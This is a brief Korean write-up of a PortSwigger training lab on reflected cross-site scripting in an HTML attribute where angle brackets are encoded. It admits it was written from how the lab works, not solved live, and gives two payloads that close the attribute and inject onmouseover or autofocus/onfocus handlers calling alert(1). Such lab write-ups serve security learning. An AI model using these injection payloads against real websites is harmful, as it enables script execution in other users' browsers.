# 꺾쇠괄호가 HTML 인코딩된 속성 안의 Reflected XSS

- 원문: [Lab](https://portswigger.net/web-security/cross-site-scripting/contexts/lab-attribute-angle-brackets-html-encoded)
- 난이도: 🟢 초급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

검색어가 속성값 안에 들어가고 꺾쇠(`<`,`>`)는 HTML 인코딩된다. 꺾쇠 없이 이벤트 핸들러를 추가.

## 풀이

```
"onmouseover="alert(1)
" autofocus onfocus=alert(1) x="
```

## 포인트

- 태그를 못 열므로 현재 속성을 닫고 새 이벤트 핸들러 속성을 붙인다.
